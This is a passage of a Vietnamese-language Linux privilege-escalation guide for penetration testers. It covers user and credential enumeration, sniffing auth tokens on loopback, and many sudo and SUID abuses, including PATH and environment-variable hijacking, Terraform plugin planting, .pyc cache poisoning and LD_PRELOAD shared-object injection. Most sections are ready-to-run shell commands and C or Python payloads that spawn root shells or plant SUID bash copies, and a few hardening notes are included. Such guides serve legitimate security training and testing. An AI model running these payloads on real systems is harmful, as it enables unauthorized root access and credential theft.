Giao diện loopback (`lo`) đặc biệt hữu ích sau khi khai thác, vì nhiều dịch vụ chỉ dùng nội bộ gửi token/cookie/thông tin xác thực qua đó:

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

Thu thập ngay, phân tích sau:

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>Người dùng

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>Liệt kê tổng quát

Kiểm tra bạn là **ai** , có những **đặc quyền** nào, hệ thống có những **người dùng** nào, ai có thể **đăng nhập** và ai có **đặc quyền root:**

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>UID lớn

Một số phiên bản Linux bị ảnh hưởng bởi lỗi cho phép người dùng có **UID > INT_MAX** leo thang đặc quyền. Thông tin thêm: [tại đây](https://gitlab.freedesktop.org/polkit/polkit/issues/74), [tại đây](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh) và [tại đây](https://twitter.com/paragonsec/status/1071152249529884674).<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**Khai thác lỗi này** bằng: **`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>Nhóm

Kiểm tra xem bạn có phải là **thành viên của nhóm nào đó** có thể cấp cho bạn đặc quyền root hay không:


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>Bảng tạm

Kiểm tra xem clipboard có chứa thông tin gì đáng chú ý không (nếu có thể)

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>Chính sách mật khẩu

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>Mật khẩu đã biết

Nếu bạn **biết bất kỳ mật khẩu nào** của môi trường, hãy **thử đăng nhập bằng mật khẩu đó với từng người dùng** .

### <span class="translation-source-anchor" id="su-brute"></span>Brute-force bằng su

Nếu không ngại gây nhiều tiếng động và máy tính có các tệp nhị phân `su` và `timeout`, bạn có thể thử brute-force người dùng bằng [su-bruteforce](https://github.com/carlospolop/su-bruteforce).\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) với tham số `-a` cũng thử brute-force người dùng.

## <span class="translation-source-anchor" id="writable-path-abuses"></span>Lạm dụng PATH có quyền ghi

### <span class="translation-source-anchor" id="path-1"></span>$PATH

Nếu phát hiện mình có thể **ghi vào một thư mục nào đó trong $PATH** , bạn có thể nâng quyền bằng cách **tạo một cửa hậu trong thư mục có quyền ghi** và đặt tên cửa hậu theo tên một lệnh sẽ được người dùng khác (lý tưởng nhất là root) thực thi và lệnh đó **không được tải từ một thư mục nằm trước** thư mục có quyền ghi của bạn trong $PATH.

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDO và SUID

Bạn có thể được phép thực thi một số lệnh bằng sudo hoặc chúng có thể có bit suid. Kiểm tra bằng lệnh sau:

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

Một số **lệnh không ngờ tới cho phép bạn đọc và/hoặc ghi tệp, thậm chí thực thi lệnh**.<sup>[[8]](#references)</sup> Ví dụ:

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

Cấu hình sudo có thể cho phép người dùng thực thi một số lệnh với quyền của người dùng khác mà không cần biết mật khẩu.

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

Trong ví dụ này, người dùng `demo` có thể chạy `vim` với quyền `root`; giờ đây, việc mở shell trở nên dễ dàng bằng cách thêm khóa SSH vào thư mục root hoặc gọi `sh`.

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>So sánh Bash không đặt dấu ngoặc kép trong tập lệnh sudo

Trong Bash, vế phải của `[[ "$protected" == $candidate ]]` là một mẫu. Nếu một tập lệnh sudo có quyền root lấy giá trị `candidate` từ một tệp do người gọi kiểm soát, giá trị như `prefix*` có thể khớp với phần đầu của chuỗi được bảo vệ. Khi đó, các nhánh xử lý thành công và lỗi khác nhau có thể làm lộ một oracle tiền tố. Hãy đặt dấu ngoặc kép cho vế phải (`[[ "$protected" == "$candidate" ]]`) khi cần so sánh chính xác theo nghĩa đen. Trước khi cho rằng phép so sánh không đặt dấu ngoặc kép có thể bị khai thác, hãy xem xét các đối số sudo thực tế, nguồn gốc đầu vào và hành vi nhánh có thể quan sát được. [Sổ tay GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html) định nghĩa hành vi mẫu này.

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>Tệp dự án PrusaSlicer khi dùng sudo

Một cấp quyền sudo không hạn chế, có khả năng chạy với quyền root cho `prusaslicer` hoặc `prusa-slicer` cần được xem xét nếu người gọi có thể chọn dự án `.3mf` sẽ được cắt lát. Một dự án có thể chứa tập lệnh hậu xử lý chạy khi xuất G-code; các dự án được tạo tác có thể thực thi lệnh trong PrusaSlicer đến phiên bản 2.6.1 ([CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)). Hãy xác nhận quy tắc sudo có hiệu lực, phiên bản tệp nhị phân và các bản vá của nhà cung cấp, nguồn dự án cũng như liệu đường dẫn xuất liên quan có được chạy hay không trước khi kết luận rằng ranh giới đặc quyền có thể bị vượt qua. Đối số dự án cố định hoặc chính sách `NOEXEC` có hiệu lực có thể làm thay đổi kết quả. Chỉ phát hiện thấy phần mềm cắt lát được cài đặt không đủ để xác lập một con đường leo thang đặc quyền.

### SETENV

Chỉ thị này cho phép người dùng **đặt biến môi trường** khi thực thi một chương trình nào đó:

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

Ví dụ này, **dựa trên máy Admirer của HTB**, **dễ bị khai thác** bằng cách **chiếm quyền PYTHONPATH** để tải một thư viện Python tùy ý khi chạy tập lệnh với quyền root:

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>Đầu độc `__pycache__` / `.pyc` có thể ghi được trong các lần nhập Python được sudo cho phép

Nếu một **tập lệnh Python được sudo cho phép** nhập một mô-đun có thư mục gói chứa **`__pycache__` có thể ghi**, bạn có thể thay thế tệp `.pyc` đã lưu trong bộ nhớ đệm và thực thi mã với quyền người dùng đặc quyền ở lần nhập tiếp theo.<sup>[[30]](#references)</sup>

- Vì sao cách này hiệu quả:
  - CPython lưu bộ nhớ đệm mã byte trong `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>.
  - Trình thông dịch xác thực **phần đầu** (mã ma thuật + siêu dữ liệu dấu thời gian/hash gắn với mã nguồn), sau đó thực thi đối tượng mã đã tuần tự hóa nằm sau phần đầu đó.
  - Nếu bạn có thể **xóa rồi tạo lại** tệp bộ nhớ đệm vì thư mục có thể ghi, thì vẫn có thể thay thế tệp `.pyc` thuộc sở hữu root nhưng không thể ghi.
- Đường dẫn thường gặp:
  - `sudo -l` hiển thị một tập lệnh Python hoặc trình bao bọc mà bạn có thể chạy với quyền root.
  - Tập lệnh đó nhập một mô-đun cục bộ từ `/opt/app/`, `/usr/local/lib/...`, v.v.
  - Thư mục `__pycache__` của mô-đun được nhập có thể được người dùng của bạn hoặc mọi người ghi.

Liệt kê nhanh:

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

Nếu có thể kiểm tra tập lệnh đặc quyền, hãy xác định các mô-đun được nhập và đường dẫn bộ nhớ đệm của chúng:<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
spec = importlib.util.find_spec("target_module")
print(spec.origin)
print(spec.cached)
PY
```

Quy trình khai thác:

1. Chạy tập lệnh được sudo cho phép một lần để Python tạo tệp bộ nhớ đệm hợp lệ nếu tệp đó chưa tồn tại.
2. Đọc 16 byte đầu tiên của tệp `.pyc` hợp lệ rồi dùng lại chúng trong tệp bị đầu độc.
3. Biên dịch một đối tượng mã tải trọng, dùng `marshal.dumps(...)` để tuần tự hóa nó, xóa tệp bộ nhớ đệm ban đầu rồi tạo lại tệp với phần đầu gốc kèm mã byte độc hại của bạn.
4. Chạy lại tập lệnh được phép dùng sudo để quá trình nhập thực thi payload của bạn với quyền root.

Lưu ý quan trọng:

- Việc dùng lại tiêu đề ban đầu là then chốt vì Python kiểm tra siêu dữ liệu bộ nhớ đệm với tệp nguồn, chứ không kiểm tra xem phần thân bytecode có thực sự khớp với mã nguồn hay không.
- Điều này đặc biệt hữu ích khi tệp nguồn thuộc sở hữu của root và không thể ghi, nhưng thư mục `__pycache__` chứa nó thì có thể ghi.
- `PYTHONDONTWRITEBYTECODE=1` và `python -B` ngăn Python ghi các tệp `.pyc` mới; chúng **không** ngăn Python tải bộ nhớ đệm hợp lệ đã bị kẻ tấn công thay thế. Ranh giới then chốt là liệu người dùng có đặc quyền thấp hơn có thể thay thế bộ nhớ đệm mà quá trình nhập có đặc quyền chấp nhận hay không. Python kiểm tra siêu dữ liệu dấu thời gian/kích thước hoặc mã băm trước khi tải bytecode đã lưu vào bộ nhớ đệm. Xem [tài liệu tham khảo về quá trình nhập của Python](https://docs.python.org/3.12/reference/import.html#cached-bytecode-invalidation) và [tài liệu về dòng lệnh](https://docs.python.org/3.12/using/cmdline.html#envvar-PYTHONDONTWRITEBYTECODE).

Dạng tối giản của bằng chứng khái niệm:

```python
import marshal, pathlib, subprocess, tempfile

pyc = pathlib.Path("/opt/app/__pycache__/target.cpython-312.pyc")
header = pyc.read_bytes()[:16]
payload = "import os; os.system('cp /bin/bash /tmp/rbash && chmod 4755 /tmp/rbash')"

with tempfile.TemporaryDirectory() as d:
    src = pathlib.Path(d) / "x.py"
    src.write_text(payload)
    code = compile(src.read_text(), str(src), "exec")
    pyc.unlink()
    pyc.write_bytes(header + marshal.dumps(code))

subprocess.run(["sudo", "/opt/app/runner.py"])
```

Hardening:

- Đảm bảo không có thư mục nào trong đường dẫn nhập Python có đặc quyền có thể bị người dùng ít đặc quyền ghi, bao gồm cả `__pycache__`.
- Kiểm tra quyền sở hữu và quyền truy cập của thư mục bộ nhớ đệm, bao gồm cả các tệp `.pyc` hiện có. Tắt việc ghi bytecode có thể giảm việc tạo bộ nhớ đệm mới, nhưng không vô hiệu hóa bộ nhớ đệm hiện có có thể bị thay thế.
- Hãy coi các mô-đun Python cục bộ có thể ghi và thư mục bộ nhớ đệm có thể ghi giống như cách bạn coi các tập lệnh shell hoặc thư viện dùng chung có thể ghi được thực thi bởi root.

### <span class="translation-source-anchor" id="bash_env-preserved-via-sudo-env_keep--root-shell"></span>BASH_ENV được giữ lại qua sudo env_keep → shell root

Nếu sudoers giữ lại `BASH_ENV` (ví dụ: `Defaults env_keep+="ENV BASH_ENV"`), bạn có thể tận dụng hành vi khởi động không tương tác của Bash để chạy mã tùy ý với quyền root khi gọi một lệnh được cho phép.<sup>[[24]](#references)</sup>

- Vì sao cách này hoạt động: Với shell không tương tác, Bash đánh giá `$BASH_ENV` và nạp tệp đó trước khi chạy tập lệnh đích. Nhiều quy tắc sudo cho phép chạy một tập lệnh hoặc một trình bao bọc shell. Nếu sudo giữ lại `BASH_ENV`, tệp của bạn sẽ được nạp với quyền root.<sup>[[23]](#references)</sup>

- Requirements:
  - Một quy tắc sudo mà bạn có thể chạy (bất kỳ mục tiêu nào gọi `/bin/bash` ở chế độ không tương tác, hoặc bất kỳ tập lệnh bash nào).
  - `BASH_ENV` có trong `env_keep` (kiểm tra bằng `sudo -l`).

- PoC:

```bash
cat > /dev/shm/shell.sh <<'EOF'
#!/bin/bash
/bin/bash
EOF
chmod +x /dev/shm/shell.sh
BASH_ENV=/dev/shm/shell.sh sudo /usr/bin/systeminfo   # or any permitted script/binary that triggers bash
# You should now have a root shell
```

- Hardening:
  - Xóa `BASH_ENV` (và `ENV`) khỏi `env_keep`, ưu tiên `env_reset`.
  - Tránh dùng trình bao bọc shell cho các lệnh được phép dùng sudo; hãy dùng các tệp nhị phân tối giản.
  - Cân nhắc ghi nhật ký I/O của sudo và thiết lập cảnh báo khi sử dụng các biến môi trường được giữ lại.

### <span class="translation-source-anchor" id="terraform-via-sudo-with-preserved-home-env_reset"></span>Terraform qua sudo với HOME được giữ lại (!env_reset)

Khi sudo cho phép chạy Terraform với tư cách người dùng có đặc quyền cao hơn, `!env_reset` là dấu hiệu cho thấy cần kiểm tra những biến môi trường nào thực sự được giữ lại theo quy tắc cụ thể đó. Hãy xác nhận `HOME` hoặc `TF_CLI_CONFIG_FILE` thực tế trước khi coi `.terraformrc` hoặc `terraform.rc` mà người gọi có thể ghi là cấu hình CLI đang hoạt động. Mục `provider_installation.dev_overrides` chỉ có tác dụng nếu lệnh Terraform cố định tải nhà cung cấp đó và người gọi có thể đặt tệp thực thi của nhà cung cấp vào thư mục được chọn.<sup>[[25]](#references)</sup>

- Trỏ nhà cung cấp được yêu cầu đến một thư mục có quyền ghi và đặt vào đó một plugin độc hại có tên trùng với nhà cung cấp (ví dụ: `terraform-provider-examples`):

```hcl
# ~/.terraformrc
provider_installation {
  dev_overrides {
    "previous.htb/terraform/examples" = "/dev/shm"
  }
  direct {}
}
```

```bash
cat >/dev/shm/terraform-provider-examples <<'EOF'
#!/bin/bash
cp /bin/bash /var/tmp/rootsh
chown root:root /var/tmp/rootsh
chmod 6777 /var/tmp/rootsh
EOF
chmod +x /dev/shm/terraform-provider-examples
sudo /usr/bin/terraform -chdir=/opt/examples apply
```

Terraform sẽ thất bại ở bước bắt tay với plugin Go nhưng thực thi mã độc với quyền root trước khi thoát, để lại một shell SUID.

### <span class="translation-source-anchor" id="tf_var-overrides--symlink-validation-bypass"></span>Ghi đè TF_VAR + bỏ qua xác thực symlink

Có thể cung cấp biến Terraform thông qua các biến môi trường `TF_VAR_<name>` nếu quy tắc sudo cụ thể giữ lại chúng. Để **đọc** qua symlink nguồn, cũng cần một nhà cung cấp đi theo liên kết và sao chép nội dung được bảo vệ đến đích mà người gọi có thể đọc. Riêng việc **ghi** qua symlink đích cần có mục đích do người gọi kiểm soát và một nhà cung cấp đặc quyền đi theo liên kết khi ghi; một công việc được lên lịch chạy sau đó chỉ là một trong những hậu quả có thể xảy ra. Trước khi thử một trong hai cách, hãy kiểm tra chính xác quyền cấp qua sudo, các tệp `.tf` liên quan, cấu hình CLI được chọn và quyền sở hữu đường dẫn bằng các lệnh chỉ đọc như `sudo -l`, `stat` và `readlink`. Các bước xác thực cú pháp yếu như `strcontains(var.source_path, "/root/examples/") && !strcontains(var.source_path, "..")` không phân giải symlink:<sup>[[25]](#references)</sup>

```bash
mkdir -p /dev/shm/root/examples
ln -s /root/root.txt /dev/shm/root/examples/flag
TF_VAR_source_path=/dev/shm/root/examples/flag sudo /usr/bin/terraform -chdir=/opt/examples apply
cat /home/$USER/docker/previous/public/examples/flag
```

Terraform phân giải symlink và sao chép `/root/root.txt` thực tế vào một đích mà kẻ tấn công có thể đọc. Có thể dùng cách tương tự để **ghi** vào các đường dẫn đặc quyền bằng cách tạo trước symlink đích (ví dụ: trỏ đường dẫn đích của nhà cung cấp vào bên trong `/etc/cron.d/`).

### requiretty / !requiretty

Trên một số bản phân phối cũ, sudo có thể được cấu hình với `requiretty`, buộc sudo chỉ chạy từ TTY tương tác. Nếu đặt `!requiretty` (hoặc không có tùy chọn này), sudo có thể được thực thi từ các ngữ cảnh không tương tác như shell ngược, tác vụ cron hoặc tập lệnh.

```bash
Defaults !requiretty
```

Bản thân điều này không phải là một lỗ hổng trực tiếp, nhưng nó mở rộng các tình huống có thể lạm dụng quy tắc sudo mà không cần PTY đầy đủ.

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / secure_path không an toàn → chiếm quyền PATH

Nếu `sudo -l` hiển thị `env_keep+=PATH` hoặc `secure_path` chứa các mục mà kẻ tấn công có quyền ghi (ví dụ: `/home/<user>/bin`), một lệnh bên ngoài không ghi rõ đường dẫn bên trong mục tiêu được sudo cho phép có thể bị thay thế.<sup>[[3]](#references)</sup> Việc thiếu `secure_path` hiệu lực cũng cần được xem xét **nếu** môi trường sudo của lệnh giữ lại một `PATH` do người gọi kiểm soát; chỉ riêng việc thiếu nó không chứng minh điều đó. Đọc tập lệnh được cho phép mà không chạy nó, sau đó xác minh chính xác quy tắc RunAs và đối số, đường dẫn tìm kiếm lệnh có hiệu lực, cũng như một thư mục đứng trước có quyền ghi và quyền truy cập, chứa tên lệnh. Xác thực, `NOEXEC`, lệnh tích hợp của shell và đường dẫn lệnh tuyệt đối có thể làm thay đổi kết quả.

- Yêu cầu: có quy tắc sudo (thường là `NOPASSWD`) chạy một tập lệnh/tệp nhị phân gọi các lệnh không dùng đường dẫn tuyệt đối (`free`, `df`, `ps`, v.v.) và có một mục PATH có quyền ghi được tìm kiếm trước tiên.

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>Thực thi sudo bỏ qua đường dẫn
**Chuyển** sang đọc các tệp khác hoặc dùng **symlink**. Ví dụ trong tệp sudoers: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

Nếu dùng **ký tự đại diện** (\*), cách này còn dễ hơn:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**Biện pháp đối phó**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>Lệnh sudo/tệp nhị phân SUID không có đường dẫn lệnh

Nếu **quyền sudo** được cấp cho một lệnh duy nhất **mà không chỉ định đường dẫn**: _hacker10 ALL= (root) less_ , bạn có thể khai thác điều này bằng cách thay đổi biến PATH

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

Kỹ thuật này cũng có thể được sử dụng nếu một tệp nhị phân **suid** **thực thi một lệnh khác mà không chỉ định đường dẫn đến lệnh đó (hãy luôn kiểm tra bằng** _**strings**_ **nội dung của tệp nhị phân SUID đáng ngờ)**.

[Ví dụ về tải trọng để thực thi.](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>Tệp nhị phân SUID có đường dẫn lệnh

Nếu tệp nhị phân **suid** **thực thi một lệnh khác bằng cách chỉ định đường dẫn**, bạn có thể thử **xuất một hàm** có tên trùng với lệnh mà tệp suid gọi.

Ví dụ: nếu một tệp nhị phân suid gọi _**/usr/sbin/service apache2 start**_ , bạn cần thử tạo hàm rồi xuất hàm đó:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

Sau đó, khi bạn gọi tệp nhị phân suid, hàm này sẽ được thực thi

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>Trình bao bọc lệnh copy SUID tùy chỉnh

Một tiện ích SUID thuộc sở hữu của root, chấp nhận đường dẫn nguồn và đích, có thể vượt qua hai ranh giới tin cậy khác nhau. Nếu tiện ích này tạo lệnh shell từ một trong hai đối số (ví dụ: truyền lệnh `cp` được tạo sẵn cho `system()`), các ký tự đặc biệt của shell có thể thực thi một lệnh khác với quyền hiệu lực của tiện ích. Ngay cả khi tiện ích gọi `cp` một cách an toàn mà không dùng shell, đường dẫn đích không bị giới hạn vẫn có thể cho phép ghi tùy ý với quyền đặc biệt vào các tệp như `/etc/passwd`. Hãy xem xét cách trình bao bọc xử lý đối số, hành vi của UID hiệu lực, các giới hạn đối với đích và việc tệp được sao chép có giữ nguyên nội dung do người gọi kiểm soát hay không; chỉ riêng lỗi `cp` chung chung hoặc bit SUID không chứng minh được khả năng khai thác theo cách nào. Hãy liệt kê tệp nhị phân và quyền một cách thụ động trước khi thử nghiệm thủ công.

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>Tập lệnh có thể ghi được, được trình bao bọc SUID thực thi

Một cấu hình sai thường gặp trong ứng dụng tùy chỉnh là trình bao bọc tệp nhị phân SUID thuộc sở hữu của root thực thi một tập lệnh, trong khi người dùng có quyền thấp có thể ghi vào chính tập lệnh đó.

Mẫu điển hình:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

Nếu có thể ghi vào `/usr/local/bin/backup.sh`, bạn có thể nối thêm các lệnh tải trọng rồi thực thi trình bao bọc SUID:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

Kiểm tra nhanh:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

Cách tấn công này đặc biệt phổ biến ở các trình bao bọc "bảo trì"/"sao lưu" được cung cấp trong `/usr/local/bin`.

### LD_PRELOAD & **LD_LIBRARY_PATH**

Biến môi trường **LD_PRELOAD** dùng để chỉ định một hoặc nhiều thư viện dùng chung (tệp .so) sẽ được bộ nạp tải trước tất cả các thư viện khác, bao gồm cả thư viện C chuẩn (`libc.so`). Quá trình này được gọi là nạp trước thư viện.

Tuy nhiên, để duy trì tính bảo mật của hệ thống và ngăn tính năng này bị khai thác, đặc biệt là với các tệp thực thi **suid/sgid** , hệ thống áp dụng một số điều kiện:

- Bộ nạp bỏ qua **LD_PRELOAD** đối với các tệp thực thi mà ID người dùng thực (_ruid_) không khớp với ID người dùng hiệu lực (_euid_).
- Đối với các tệp thực thi suid/sgid, chỉ những thư viện nằm trong các đường dẫn chuẩn và cũng có quyền suid/sgid mới được nạp trước.

Có thể xảy ra leo thang đặc quyền nếu bạn có thể thực thi lệnh bằng `sudo` và kết quả của `sudo -l` có dòng **env_keep+=LD_PRELOAD**. Cấu hình này cho phép biến môi trường **LD_PRELOAD** được giữ lại và nhận diện ngay cả khi chạy lệnh bằng `sudo`, có khả năng dẫn đến việc thực thi mã tùy ý với đặc quyền cao hơn.<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

Lưu thành **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

Sau đó, **biên dịch nó** bằng:

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

Cuối cùng, **leo thang đặc quyền** bằng cách chạy

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> Có thể lợi dụng cách leo thang đặc quyền tương tự nếu kẻ tấn công kiểm soát biến môi trường **LD_LIBRARY_PATH** , vì họ kiểm soát đường dẫn nơi các thư viện được tìm kiếm.

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>Nhị phân SUID – chèn .so

Khi gặp một tệp nhị phân có quyền **SUID** trông bất thường, bạn nên kiểm tra xem nó có tải các tệp **.so** đúng cách hay không. Có thể kiểm tra bằng cách chạy lệnh sau:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

Ví dụ, nếu gặp lỗi như _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (No such file or directory)"_ , điều đó cho thấy có thể khai thác.

Để khai thác lỗi này, hãy tạo một tệp C, chẳng hạn _"/path/to/.config/libcalc.c"_, chứa đoạn mã sau:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

Sau khi được biên dịch và thực thi, đoạn mã này nhằm nâng cao đặc quyền bằng cách thay đổi quyền tệp và chạy một shell với đặc quyền cao hơn.

Biên dịch tệp C ở trên thành tệp đối tượng dùng chung (.so) bằng lệnh:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

Cuối cùng, chạy tệp nhị phân SUID bị ảnh hưởng để kích hoạt khai thác, có thể dẫn đến việc xâm phạm hệ thống.

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>Chiếm quyền đối tượng dùng chung

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

Giờ đây, khi đã tìm thấy một tệp nhị phân SUID tải thư viện từ thư mục mà ta có thể ghi, hãy tạo thư viện trong thư mục đó với tên cần thiết:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

Nếu bạn gặp lỗi như

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

điều đó có nghĩa là thư viện bạn tạo cần có một hàm tên là `a_function_name`.

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) là danh sách được tuyển chọn gồm các tệp nhị phân Unix mà kẻ tấn công có thể khai thác để vượt qua các hạn chế bảo mật cục bộ. [**GTFOArgs**](https://gtfoargs.github.io/) cũng tương tự, nhưng dành cho trường hợp bạn **chỉ có thể chèn đối số** vào lệnh.

Dự án tập hợp các chức năng hợp lệ của những tệp nhị phân Unix có thể bị lợi dụng để thoát khỏi shell bị giới hạn, leo thang hoặc duy trì đặc quyền nâng cao, truyền tệp, khởi chạy shell bind và reverse, cũng như hỗ trợ các tác vụ hậu khai thác khác.

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

Nếu có thể truy cập `sudo -l`, bạn có thể dùng công cụ [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) để kiểm tra xem công cụ có tìm ra cách khai thác quy tắc sudo nào không.

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Tái sử dụng mã thông báo Sudo

Trong trường hợp bạn có **quyền truy cập sudo** nhưng không có mật khẩu, bạn có thể nâng quyền bằng cách **chờ lệnh sudo được thực thi rồi chiếm quyền điều khiển mã thông báo phiên**.<sup>[[18]](#references)</sup>

Các yêu cầu để nâng quyền:

- Bạn đã có một shell với tư cách người dùng "_sampleuser_"
- "_sampleuser_" đã **sử dụng `sudo`** để thực thi một lệnh nào đó trong **15 phút vừa qua** (theo mặc định, đây là thời hạn của mã thông báo sudo cho phép chúng ta dùng `sudo` mà không cần nhập mật khẩu)
- `cat /proc/sys/kernel/yama/ptrace_scope` có giá trị 0
- Có thể truy cập `gdb` (bạn có thể tải nó lên)

(Bạn có thể tạm thời bật `ptrace_scope` bằng `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` hoặc bật vĩnh viễn bằng cách sửa đổi `/etc/sysctl.d/10-ptrace.conf` và đặt `kernel.yama.ptrace_scope = 0`)

